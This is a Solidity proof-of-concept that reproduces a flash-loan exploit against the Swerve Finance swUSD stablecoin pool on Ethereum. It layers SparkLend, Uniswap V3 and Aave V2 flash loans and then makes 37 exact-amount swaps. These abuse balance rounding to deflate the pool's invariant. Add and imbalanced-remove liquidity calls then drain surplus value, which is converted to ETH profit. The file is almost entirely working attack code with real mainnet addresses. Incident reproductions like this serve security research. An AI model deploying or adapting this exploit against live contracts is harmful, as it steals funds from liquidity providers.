// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

// Playground reproduction of the 2026-12-28 Swerve Finance incident (Ethereum).
// Same calls as the Foundry suite, with no cheats: layered public flash loans
// (SparkLend, Uniswap V3, Aave V2) supply the four-coin working capital, so the
// contract starts empty and the ETH left after every loan is repaid is the profit.
//
// The Swerve swUSD pool holds DAI/USDC/USDT/TUSD, abandoned down to ~301K of total
// reserves, and delegatecalls Curve's sUSD swap logic. That code stores the bought
// coin's balance rounded down to a whole token unit, and nothing checks that a swap
// leaves the invariant D no lower. 37 exchanges press coin 1 (USDC) down to a single
// unit; from the 24th the rounding outweighs the swap fee and D falls from 302,844 to
// 236,033. add_liquidity against that deflated D mints an outsized LP amount, and
// remove_liquidity_imbalance pulls the four-coin set back out for more value than went in.

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IWETH is IERC20 {
    function withdraw(uint256 wad) external;
}

// Swerve / Curve y-pool fork (int128 coin indices)
interface ISwervePool {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
    function add_liquidity(uint256[4] calldata amounts, uint256 min_mint_amount) external;
    function remove_liquidity_imbalance(uint256[4] calldata amounts, uint256 max_burn_amount) external;
    function balances(int128 i) external view returns (uint256);
}

interface ICurve3Pool {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
}

// Aave V2 LendingPool / SparkLend Pool share this flashLoan signature
interface IAaveFlashPool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata interestRateModes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface IUniV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256);
}

contract Exploit {
    IERC20 constant DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    IERC20 constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 constant USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 constant TUSD = IERC20(0x0000000000085d4780B73119b644AE5ecd22b376);
    IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    ISwervePool constant swerve = ISwervePool(0x329239599afB305DA0A2eC69c58F8a6697F9F88d);
    ICurve3Pool constant curve3 = ICurve3Pool(0xbEbc44782C7dB0a1A60Cb6fe97d0b483032FF1C7);

    IAaveFlashPool constant SPARK = IAaveFlashPool(0xC13e21B648A5Ee794902342038FF3aDAB66BE987);
    IAaveFlashPool constant AAVE_V2 = IAaveFlashPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);
    IUniV3Pool constant UNIV3_USDC_USDT = IUniV3Pool(0x3416cF6C708Da44DB2624D63ea0AAef7113527C6);
    ISwapRouter constant ROUTER = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);

    uint256 constant SPARK_DAI = 46_000_000e18;
    uint256 constant SPARK_USDT = 12_000_000e6;
    uint256 constant UNIV3_USDC = 7_000_000e6;
    uint256 constant UNIV3_USDT = 14_000_000e6;
    uint256 constant AAVE_TUSD = 123_000e18;

    // USDT's approve/transfer return no data, so route all token calls through these empty-return
    // tolerant helpers instead of the bool-returning IERC20 methods.
    function _approve(IERC20 t, address spender, uint256 amount) internal {
        (bool ok, bytes memory d) = address(t).call(abi.encodeWithSignature("approve(address,uint256)", spender, amount));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "approve failed");
    }

    function _transfer(IERC20 t, address to, uint256 amount) internal {
        (bool ok, bytes memory d) = address(t).call(abi.encodeWithSignature("transfer(address,uint256)", to, amount));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "transfer failed");
    }

    function run() external payable {
        // Layer 1: SparkLend flash (DAI + USDT). The nested flashes and the core run
        // inside executeOperation; repayment is handled there.
        address[] memory assets = new address[](2);
        assets[0] = address(DAI);
        assets[1] = address(USDT);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = SPARK_DAI;
        amounts[1] = SPARK_USDT;
        uint256[] memory modes = new uint256[](2); // all 0 = no debt, repay in full
        SPARK.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);

        // All flash legs repaid. Consolidate the stablecoin profit to USDC, then to ETH.
        _approve(DAI, address(curve3), type(uint256).max);
        _approve(USDT, address(curve3), type(uint256).max);
        curve3.exchange(0, 1, DAI.balanceOf(address(this)), 0); // DAI -> USDC
        curve3.exchange(2, 1, USDT.balanceOf(address(this)), 0); // USDT -> USDC

        uint256 usdcBal = USDC.balanceOf(address(this));
        _approve(USDC, address(ROUTER), usdcBal);
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(USDC),
                tokenOut: address(WETH),
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: usdcBal,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        WETH.withdraw(WETH.balanceOf(address(this))); // the ETH left here is the profit
    }

    // Shared by SparkLend (layer 1) and Aave V2 (layer 3); distinguished by msg.sender.
    function executeOperation(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        if (msg.sender == address(AAVE_V2)) {
            // Layer 3 (innermost): all four coins are now in hand. Run the manipulation.
            _runCore();
            _approve(TUSD, address(AAVE_V2), amounts[0] + premiums[0]); // repay Aave V2 (TUSD + premium)
            return true;
        }

        // Layer 1 (SparkLend): pull USDC/USDT via a nested Uniswap V3 flash.
        UNIV3_USDC_USDT.flash(address(this), UNIV3_USDC, UNIV3_USDT, "");

        _approve(DAI, address(SPARK), amounts[0] + premiums[0]); // repay SparkLend
        _approve(USDT, address(SPARK), amounts[1] + premiums[1]);
        return true;
    }

    // Layer 2: Uniswap V3 USDC/USDT flash callback (token0 = USDC, token1 = USDT).
    function uniswapV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata) external {
        // trigger the innermost Aave V2 flash, which runs the core manipulation
        address[] memory assets = new address[](1);
        assets[0] = address(TUSD);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = AAVE_TUSD;
        uint256[] memory modes = new uint256[](1);
        AAVE_V2.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);

        _transfer(USDC, address(UNIV3_USDC_USDT), UNIV3_USDC + fee0); // repay Uniswap V3
        _transfer(USDT, address(UNIV3_USDC_USDT), UNIV3_USDT + fee1);
    }

    function _runCore() internal {
        _approve(DAI, address(swerve), type(uint256).max);
        _approve(USDC, address(swerve), type(uint256).max);
        _approve(USDT, address(swerve), type(uint256).max);
        _approve(TUSD, address(swerve), type(uint256).max);

        // 37 exchanges press coin 1 (USDC) down to a single unit (exact dx values from the trace);
        // each stores USDC's balance rounded down, and from the 24th the invariant D falls.
        swerve.exchange(3, 1, 123000000000000000000000, 0);
        swerve.exchange(0, 1, 28584141643824027997514, 0);
        swerve.exchange(2, 1, 27166486865, 0);
        swerve.exchange(0, 1, 40303639717791879476494, 0);
        swerve.exchange(2, 1, 36946422136, 0);
        swerve.exchange(0, 1, 56828132002086550061857, 0);
        swerve.exchange(2, 1, 50247134105, 0);
        swerve.exchange(0, 1, 80127666122942035587218, 0);
        swerve.exchange(2, 1, 68336102383, 0);
        swerve.exchange(0, 1, 112980009233348270177978, 0);
        swerve.exchange(2, 1, 92937099241, 0);
        swerve.exchange(0, 1, 159301813019021060950949, 0);
        swerve.exchange(2, 1, 126394454967, 0);
        swerve.exchange(0, 1, 224615556356819695940838, 0);
        swerve.exchange(2, 1, 171896458755, 0);
        swerve.exchange(0, 1, 316707934463115771276581, 0);
        swerve.exchange(2, 1, 233779183907, 0);
        swerve.exchange(0, 1, 446558187592993237499979, 0);
        swerve.exchange(2, 1, 317939690114, 0);
        swerve.exchange(0, 1, 629647044506120464874971, 0);
        swerve.exchange(2, 1, 432397978555, 0);
        swerve.exchange(0, 1, 887802332753629855473709, 0);
        swerve.exchange(2, 1, 588061250835, 0);
        swerve.exchange(0, 1, 1251801289182618096217930, 0);
        swerve.exchange(2, 1, 799763301135, 0);
        swerve.exchange(0, 1, 1765039817747491515667281, 0);
        swerve.exchange(2, 1, 1087678089544, 0);
        swerve.exchange(0, 1, 2488706143023963037090866, 0);
        swerve.exchange(2, 1, 1479242201780, 0);
        swerve.exchange(0, 1, 3509075661663787882298121, 0);
        swerve.exchange(2, 1, 2011769394420, 0);
        swerve.exchange(0, 1, 4947796682945940914040351, 0);
        swerve.exchange(2, 1, 2736006376412, 0);
        swerve.exchange(0, 1, 6976393322953776688796895, 0);
        swerve.exchange(2, 1, 3720968671920, 0);
        swerve.exchange(0, 1, 9836714585364825131203622, 0);
        swerve.exchange(2, 1, 5060517393811, 0);

        // VULN: mint an outsized LP amount against the deflated invariant D
        swerve.add_liquidity([uint256(0), 7_000_000e6, 0, 0], 0);
        // withdraw the imbalanced four-coin set — more value than was supplied
        swerve.remove_liquidity_imbalance(
            [
                uint256(33_777_050_653_632_481_561_158_080),
                6_948_349_274_696,
                19_065_859_429_094,
                123_110_700_000_000_000_000_000
            ],
            64_022_191_630_877_370_485_197_187
        );
    }

    receive() external payable {}
}
